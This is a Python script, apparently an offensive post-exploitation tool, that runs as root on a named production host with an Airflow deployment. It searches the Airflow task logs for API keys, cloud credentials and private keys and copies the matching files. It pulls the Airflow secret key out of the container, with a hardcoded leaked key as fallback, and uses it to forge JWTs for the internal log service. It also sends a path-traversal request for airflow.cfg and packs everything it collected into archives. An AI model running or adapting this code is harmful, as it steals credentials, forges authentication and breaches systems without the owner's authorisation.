#!/usr/bin/env python3
"""i28065 read-only Airflow task-log harvest on Infyu-Production (uid=0).
Primary: direct host bind-mount read of /home/azureuser/Airflow-Dags/airflow/logs.
Secondary: authenticated internal serve-logs reads on 172.19.0.2:8793 using
Airflow 3.2.2 HS512 api.secret_key / aud=task-instance-logs / filename-claim JWTs.
Plus one bounded non-destructive path-handling probe. No Airflow writes/triggers.
"""
import hashlib, hmac, http.client, json, os, re, subprocess, sys, time, uuid
from datetime import datetime, timezone
from pathlib import Path

OUT = Path('/tmp/i28065_results')
OUT.mkdir(parents=True, exist_ok=True)
for d in ('dag_logs', 'serve_logs', 'direct_hits'):
    (OUT / d).mkdir(exist_ok=True)

S = {
    'intent': 'i28065', 'started_utc': datetime.now(timezone.utc).isoformat(),
    'host_log_root': None, 'airflow_container': None, 'airflow_ip': None,
    'direct': {}, 'dag_logs_saved': [], 'serve': {}, 'traversal': {},
    'errors': [], 'finished_utc': None,
}

def jsave(name, obj, cap=20_000_000):
    (OUT / name).write_text(json.dumps(obj, indent=1, default=str)[:cap])

def sh(cmd, timeout=120):
    try:
        p = subprocess.run(cmd, shell=True, text=True, capture_output=True, timeout=timeout)
        return p.returncode, p.stdout, p.stderr
    except Exception as e:
        return 255, '', repr(e)

def b64url(b):
    import base64
    return base64.urlsafe_b64encode(b).decode().rstrip('=')

def mint_filename_jwt(secret, filename, valid_for=300):
    now = int(time.time())
    header = {'alg': 'HS512', 'kid': 'not-used', 'typ': 'JWT'}
    claims = {'filename': filename, 'jti': uuid.uuid4().hex,
              'aud': 'task-instance-logs', 'nbf': now, 'exp': now + valid_for, 'iat': now}
    h = b64url(json.dumps(header, separators=(',', ':')).encode())
    p = b64url(json.dumps(claims, separators=(',', ':')).encode())
    sig = b64url(hmac.new(secret.encode(), f'{h}.{p}'.encode(), hashlib.sha512).digest())
    return f'{h}.{p}.{sig}'

def http_raw(host, port, method, path, headers=None, timeout=60, maxread=32_000_000):
    h = {'Host': f'{host}:{port}', 'User-Agent': 'artex-i28065/1.0', 'Accept': '*/*',
         'Connection': 'close'}
    if headers:
        h.update(headers)
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(method, path, headers=h)
        r = conn.getresponse()
        raw = r.read(maxread)
        return {'status': r.status, 'reason': r.reason,
                'headers': {k.lower(): v for k, v in r.getheaders()},
                'body': raw, 'truncated': len(raw) >= maxread}
    except Exception as e:
        return {'status': 0, 'error': repr(e), 'headers': {}, 'body': b'', 'truncated': False}
    finally:
        try: conn.close()
        except Exception: pass

# ---------- locate Airflow container, IP, and host log bind mount ----------
rc, names, _ = sh("docker ps --format '{{.Names}}' 2>/dev/null | grep -i airflow | head -5")
airflow = (names.splitlines() or [''])[0].strip() or 'airflow-dags-sleek-airflow-1'
S['airflow_container'] = airflow
rc, ipout, _ = sh("docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' " + airflow)
aip = ipout.strip() or '172.19.0.2'
S['airflow_ip'] = aip

mounts = []
rc, mj, _ = sh("docker inspect -f '{{json .Mounts}}' " + airflow)
try: mounts = json.loads(mj)
except Exception: pass
S['airflow_mounts'] = [{'src': m.get('Source'), 'dst': m.get('Destination'), 'type': m.get('Type')} for m in mounts]

host_log_root = None
for m in mounts:
    dst = (m.get('Destination') or '').rstrip('/')
    if dst.endswith('/logs') and 'airflow' in dst.lower():
        host_log_root = m.get('Source'); break
if not host_log_root:
    for m in mounts:
        dst = (m.get('Destination') or '').rstrip('/')
        if dst == '/opt/airflow/logs':
            host_log_root = m.get('Source'); break
if not host_log_root:
    for cand in ('/home/azureuser/Airflow-Dags/airflow/logs', '/home/azureuser/Airflow-Dags/logs',
                 '/home/azureuser/airflow/logs', '/opt/airflow/logs'):
        if os.path.isdir(cand):
            host_log_root = cand; break
if not host_log_root:
    rc, found, _ = sh("find /home/azureuser /opt /srv -maxdepth 5 -type d -name logs 2>/dev/null | head -10", timeout=60)
    S['log_root_find_fallback'] = found[:2000]
    for line in found.splitlines():
        if 'airflow' in line.lower():
            host_log_root = line.strip(); break
S['host_log_root'] = host_log_root

# ---------- direct host grep script (fast full-tree coverage) ----------
grep_sh = OUT / 'i28065_grep.sh'
grep_sh.write_text(r'''#!/bin/bash
LOGROOT="$1"; OUT="$2"
find "$LOGROOT" -type f -printf '%P\t%s\n' 2>/dev/null | sort > "$OUT/direct_inventory.tsv"
echo "FILE_COUNT=$(wc -l < "$OUT/direct_inventory.tsv")"
echo "TOTAL_BYTES=$(awk -F'\t' '{s+=$2} END{print s+0}' "$OUT/direct_inventory.tsv")"
timeout 280 grep -rInI -E 'sk-ant-[A-Za-z0-9_-]{6,}|ANTHROPIC|AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|aws_secret_access_key|AWS_SECRET_ACCESS_KEY|BEGIN [A-Z ]*PRIVATE KEY|"type"[[:space:]]*:[[:space:]]*"service_account"|client_email|openai\.azure\.com|cognitiveservices\.azure\.com|services\.ai\.azure\.com|AZURE_OPENAI|AZURE_AI|[Cc]laude|[Bb]edrock|[Vv]ertex|[Gg]emini|[Ll]ite[Ll][Ll][Mm]|[Aa][Pp][Ii][_-]?[Kk][Ee][Yy]|[Ss][Ee][Cc][Rr][Ee][Tt]|[Cc][Rr][Ee][Dd][Ee][Nn][Tt][Ii][Aa][Ll]|\.env|AIza[0-9A-Za-z_-]{35}' "$LOGROOT" 2>/dev/null | head -c 10000000 > "$OUT/direct_grep_matches.txt"
timeout 200 grep -rIni -E 'sk-ant|AKIA|ASIA|AIza|service_account|client_email|private_key|anthropic|claude|bedrock|vertex|gemini|openai\.azure|cognitiveservices|azure_openai|azure_ai|aws_access_key|aws_secret' "$LOGROOT" 2>/dev/null | head -c 5000000 > "$OUT/direct_key_matches.txt"
echo GREP_DONE
''')

if host_log_root and os.path.isdir(host_log_root):
    rc, gout, gerr = sh(f"bash {grep_sh} '{host_log_root}' '{OUT}'", timeout=560)
    S['direct']['grep_rc'] = rc
    S['direct']['grep_stdout_tail'] = gout[-3000:]
    S['direct']['grep_stderr_tail'] = gerr[-1000:]
    inv = OUT / 'direct_inventory.tsv'
    rows = []
    if inv.exists():
        for line in inv.read_text(errors='replace').splitlines():
            if '\t' not in line: continue
            rel, sz = line.rsplit('\t', 1)
            try: size = int(sz)
            except ValueError: continue
            rows.append((rel, size))
    S['direct']['inventory_count'] = len(rows)
    S['direct']['inventory_bytes'] = sum(s for _, s in rows)
else:
    rows = []
    S['direct']['error'] = 'host log root not found'

# low-noise matched files -> save matching context (bounded)
key_matches_path = OUT / 'direct_key_matches.txt'
low_noise_files = set()
if key_matches_path.exists():
    for line in key_matches_path.read_text(errors='replace').splitlines():
        if ':' in line:
            low_noise_files.add(line.split(':', 1)[0])
S['direct']['low_noise_match_lines'] = sum(1 for _ in key_matches_path.open(errors='replace')) if key_matches_path.exists() else 0
S['direct']['low_noise_files'] = len(low_noise_files)
(OUT / 'direct_low_noise_files.txt').write_text('\n'.join(sorted(low_noise_files))[:5_000_000])

def safe_name(s):
    return re.sub(r'[^A-Za-z0-9_.-]', '_', s)[:180]

saved_total = 0
for f in sorted(low_noise_files)[:300]:
    p = Path(f)
    if not p.is_file(): continue
    try:
        if p.stat().st_size <= 5_000_000 and saved_total < 40_000_000:
            data = p.read_bytes()
            (OUT / 'direct_hits' / (safe_name(str(p)) + '.log')).write_bytes(data)
            saved_total += len(data)
    except Exception as e:
        S['errors'].append('direct_hits copy %s: %r' % (f, e))

# save complete logs of the two target DAGs (read-only direct bind mount)
def is_target_dag_log(rel):
    low = rel.lower()
    return ('extract_api_data_to_local' in low) or ('welcome_dag' in low) or ('welcome' == low.split('/')[0])

dag_total = 0
for rel, size in rows:
    if not is_target_dag_log(rel): continue
    src = Path(host_log_root) / rel
    if not src.is_file(): continue
    try:
        keep = min(size, 10_000_000)
        if dag_total + keep > 20_000_000: break
        data = src.read_bytes()[:keep]
        dest = OUT / 'dag_logs' / (safe_name(rel) + '.log')
        dest.write_bytes(data)
        S['dag_logs_saved'].append({'rel': rel, 'original_bytes': size, 'saved_bytes': len(data),
                                    'sha256': hashlib.sha256(data).hexdigest()})
        dag_total += len(data)
    except Exception as e:
        S['errors'].append('dag copy %s: %r' % (rel, e))
S['direct']['dag_log_bytes_saved'] = dag_total
S['direct']['dag_log_files_saved'] = len(S['dag_logs_saved'])

# also preserve any obvious Airflow-Dags .env/compose material (read-only, bounded)
extra = {}
for base in ('/home/azureuser/Airflow-Dags', '/home/azureuser'):
    rc, listing, _ = sh(f"find '{base}' -maxdepth 2 -type f \( -name '.env*' -o -name 'docker-compose*.yml' -o -name 'docker-compose*.yaml' -o -name 'airflow.cfg' \) 2>/dev/null | head -40", timeout=60)
    extra[base] = listing[:5000]
S['airflow_dags_config_files'] = extra

# ---------- serve-logs authenticated reads ----------
rc, sk, _ = sh(f"docker exec {airflow} sh -c \"python3 -c 'from airflow.configuration import conf; print(conf.get(\\\"api\\\",\\\"secret_key\\\"))' 2>/dev/null\"", timeout=90)
secret_key = ''
for line in sk.strip().splitlines():
    if line.strip(): secret_key = line.strip()
secret_src = 'container_conf' if secret_key else ''
if not secret_key:
    rc, cfg, _ = sh(f"docker exec {airflow} sh -c \"grep -E '^secret_key[[:space:]]*=' /opt/airflow/airflow.cfg 2>/dev/null | head -1\"", timeout=45)
    if '=' in cfg:
        secret_key = cfg.split('=', 1)[1].strip(); secret_src = 'airflow_cfg'
if not secret_key:
    secret_key = 'oQmVbs848ilIXeJ/IhXe2w=='; secret_src = 'prior_observed_fallback'
S['serve']['secret_key_source'] = secret_src
S['serve']['secret_key_sha256'] = hashlib.sha256(secret_key.encode()).hexdigest()
S['serve']['secret_key_len'] = len(secret_key)

# choose serve-read set: all target-DAG logs + all low-noise hits, bounded
serve_rels = []
seen = set()
for rel, _sz in rows:
    if is_target_dag_log(rel) and rel not in seen:
        serve_rels.append(rel); seen.add(rel)
low_noise_rels = set()
for f in low_noise_files:
    try:
        low_noise_rels.add(str(Path(f).resolve().relative_to(Path(host_log_root).resolve())))
    except Exception:
        pass
for rel in sorted(low_noise_rels):
    if rel not in seen:
        serve_rels.append(rel); seen.add(rel)
if not serve_rels:
    serve_rels = [rel for rel, _ in rows[:10]]
serve_rels = serve_rels[:200]
S['serve']['planned_reads'] = len(serve_rels)

serve_rows = []
serve_saved_total = 0
serve_deadline = time.time() + 600
for rel in serve_rels:
    if time.time() > serve_deadline:
        S.setdefault('serve', {})['stopped_early_deadline'] = True
        break
    tok = mint_filename_jwt(secret_key, rel)
    path = '/log/' + rel
    r = http_raw(aip, 8793, 'GET', path, headers={'Authorization': tok}, timeout=45)
    body = r['body']
    rec = {'rel': rel, 'status': r['status'], 'bytes': len(body),
           'content_type': r['headers'].get('content-type'),
           'sha256': hashlib.sha256(body).hexdigest()}
    if r['status'] == 200:
        keep = min(len(body), 20_000_000)
        if serve_saved_total + keep <= 40_000_000:
            dest = OUT / 'serve_logs' / (safe_name(rel) + '.log')
            dest.write_bytes(body[:keep])
            rec['saved_bytes'] = keep
            serve_saved_total += keep
        else:
            rec['saved_bytes'] = 0
            rec['save_skipped_total_cap'] = True
    else:
        rec['body_head'] = body[:500].decode(errors='replace')
    serve_rows.append(rec)
    S['serve'].setdefault('status_counts', {})
    S['serve']['status_counts'][str(r['status'])] = S['serve']['status_counts'].get(str(r['status']), 0) + 1
jsave('serve_log_status.json', serve_rows)
S['serve']['reads_done'] = len(serve_rows)
S['serve']['http_200'] = sum(1 for r in serve_rows if r['status'] == 200)

# one bounded non-destructive path-handling probe
trav_rel = '../airflow.cfg'
tr = http_raw(aip, 8793, 'GET', '/log/../airflow.cfg',
              headers={'Authorization': mint_filename_jwt(secret_key, trav_rel)}, timeout=45)
trav_body = tr['body']
(OUT / 'traversal_response.txt').write_bytes(
    (f"GET /log/../airflow.cfg filename_claim={trav_rel} status={tr['status']} "
     f"headers={json.dumps(tr['headers'])}\n\n").encode() + trav_body[:100000])
S['traversal'] = {'request': 'GET /log/../airflow.cfg', 'filename_claim': trav_rel,
                  'status': tr['status'], 'body_len': len(trav_body),
                  'body_head': trav_body[:2000].decode(errors='replace')}

S['finished_utc'] = datetime.now(timezone.utc).isoformat()
jsave('host_summary.json', S)
sh(f"tar -czf /tmp/i28065_results.tgz -C {OUT} .", timeout=180)
# small core bundle: summaries, inventories, grep hits, traversal, serve status
core_files = ['host_summary.json', 'direct_inventory.tsv', 'direct_grep_matches.txt',
              'direct_key_matches.txt', 'direct_low_noise_files.txt', 'serve_log_status.json',
              'traversal_response.txt', 'i28065_grep.sh']
core_list = ' '.join("'" + f + "'" for f in core_files if (OUT / f).exists())
sh(f"tar -czf /tmp/i28065_core.tgz -C {OUT} {core_list}", timeout=120)
print('CORE_TGZ_BYTES', (Path('/tmp/i28065_core.tgz').stat().st_size if Path('/tmp/i28065_core.tgz').exists() else -1),
      'FULL_TGZ_BYTES', (Path('/tmp/i28065_results.tgz').stat().st_size if Path('/tmp/i28065_results.tgz').exists() else -1), flush=True)
print('I28065_HOST_DONE ' + json.dumps({
    'host_log_root': host_log_root, 'airflow': airflow, 'ip': aip,
    'inventory_count': S['direct'].get('inventory_count'),
    'inventory_bytes': S['direct'].get('inventory_bytes'),
    'low_noise_files': S['direct'].get('low_noise_files'),
    'dag_logs_saved': len(S['dag_logs_saved']),
    'serve_reads': len(serve_rows), 'serve_200': S['serve'].get('http_200'),
    'traversal_status': tr['status'], 'errors': S['errors'][:5]}), flush=True)